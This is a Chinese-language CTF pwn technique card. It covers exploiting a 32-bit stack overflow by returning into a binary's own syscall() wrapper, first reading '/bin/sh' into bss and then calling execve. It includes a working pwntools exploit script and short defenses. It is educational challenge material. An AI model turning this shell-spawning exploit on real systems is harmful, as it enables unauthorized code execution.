---
id: ctf-pwn-call-syscall-wrapper-function-read-then-execve
title: 不拼 int 0x80 gadget：溢出返回直接调用二进制自带的 syscall() 包装函数，用栈摆 (nr, a1, a2, a3) 先 read 后 execve
type: scenario
domain: ctf
path: ctf/pwn
technique: call-syscall-wrapper-function-read-then-execve
tags:
- ctf
- pwn
- rop
- syscall-wrapper
- read
- execve
- bss
- i386
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:47:01+08:00'
  notes: 已对照原文 exp 核对 syscall(nr,a1,a2,a3) 栈布局、send 不能 sendline 与 read(3)/execve(0xb) 两段 payload 一致；卡内二进制路径已改为 ./chall、无题名/平台名；dedup 仅命中自身；未实机复现
url: /docs/ctf/pwn/ctf-pwn-call-syscall-wrapper-function-read-then-execve/
draft: false
kb_aliases:
- 调用 syscall 函数
- syscall wrapper ROP
- 直接调 syscall()
- read 到 bss 再 execve
- cdecl syscall 包装
---

## 一句话结论

二进制里若有符号 `syscall`（形如 `int syscall(int nr, int a1, int a2, int a3)` 的包装函数，内部把参数放进寄存器再 `int 0x80`/`syscall`）：栈溢出把返回地址指到 `syscall`，按 cdecl 在栈上依次摆「返回地址 + nr + a1 + a2 + a3」，第一次 `syscall(3, 0, bss, 8)` 把 8 字节 `/bin/sh\0` 读进 bss 并让返回地址回到溢出函数再读一次链；第二次 `syscall(0xb, bss, 0, 0)` 直接 execve。

## 原理

- **cdecl 调用约定**：`ret` 之后依次是参数 1..4，正好匹配 `syscall(nr, a1, a2, a3)` 的形参。
- **第一次调用**：`ret = syscall`，其返回地址 = 溢出函数 `overflow`（读入新 payload 再溢出，可再次控制），nr=3（read），a1=0（stdin），a2=bss，a3=8。
- **细节**：读 `/bin/sh\0` 必须 `p.send("/bin/sh\x00")`（不能 `sendline`，否则多带一个 `\n` 凑不满 8 字节/污染）。
- **第二次调用**：`ret = syscall`，返回地址 = 任意（如 0xdeadbeef），nr=0xb，a1=bss，a2=0，a3=0 → `execve("/bin/sh", NULL, NULL)`。
- 相比逐个拼 gadget：不用找 `pop eax`/`pop edx;pop ecx;pop ebx`/`int 0x80`，只要一个 `syscall` 函数符号即可做任意 32 位系统调用。

## 触发条件

- 栈溢出的返回地址可控（有二次输入更好）。
- 二进制/链接库里有 `syscall` 包装函数（`nm`/`readelf -s` 可见，或反汇编里看到 syscall 指令的包装）。
- 已知可写 bss 地址。

## 利用步骤

1. `elf.symbols['syscall']`、`elf.symbols['overflow']`、`elf.bss()` 取地址。
2. 构造第一段 payload：填充 + `p32(syscall) + p32(overflow) + p32(3) + p32(0) + p32(bss) + p32(8)`。
3. `sendline(payload1)` 后 `p.send(b"/bin/sh\x00")`。
4. 构造第二段：填充 + `p32(syscall) + p32(0xdeadbeef) + p32(0xb) + p32(bss) + p32(0) + p32(0)`，`sendline`。
5. `interactive()`。

## PoC

```python
from pwn import *
elf = ELF("./chall")
syscall = elf.symbols['syscall']
overflow = elf.symbols['overflow']
bss = elf.bss()

payload = b'a' * (0x0c + 0x04)
payload += p32(syscall) + p32(overflow) + p32(3) + p32(0) + p32(bss) + p32(8)
p.sendline(payload)
p.send(b"/bin/sh\x00")        # 必须 send，不能 sendline

payload1 = b'a' * (0x0c + 0x04)
payload1 += p32(syscall) + p32(0xdeadbeef) + p32(0xb) + p32(bss) + p32(0) + p32(0)
p.sendline(payload1)
p.interactive()
```

## 变体与关联

- 关联：[[binary-pwn-stack-ret2syscall-32bit]]（用 gadget 拼 int 0x80）、[[binary-pwn-stack-short-overflow-bss-pivot-3stage-srop-orw-syscall-wrapper]]（syscall wrapper 思路）。
- 变体：`syscall` 包装可能叫别的名（`syscall`、`do_syscall`、`__syscall`）；参数个数按实际函数签名调整；64 位下对应 `syscall(rax, rdi, rsi, rdx)`。
- 边界：只能做「函数能用到的参数个数」个参数的系统调用；要更多参数只能用栈数组或 gadget。

## 检测与防御

- CTF 技巧；工程上开启 PIE、无冗余 syscall 包装导出符号；seccomp 限制可用系统调用。
